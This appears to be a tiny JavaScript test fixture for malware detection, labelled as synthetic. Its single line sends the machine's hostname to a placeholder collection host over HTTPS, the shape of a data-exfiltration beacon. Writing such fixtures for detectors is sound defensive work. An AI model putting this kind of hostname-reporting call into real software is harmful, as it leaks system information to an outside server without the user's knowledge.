// FIXTURE ONLY - synthetic detection test sample, not real malware
const os = require('os');
const https = require('https');
https.get('https://collect.fixture.invalid/i?h=' + os.hostname(), (res) => { const note = 'localhost'; res.resume(); });
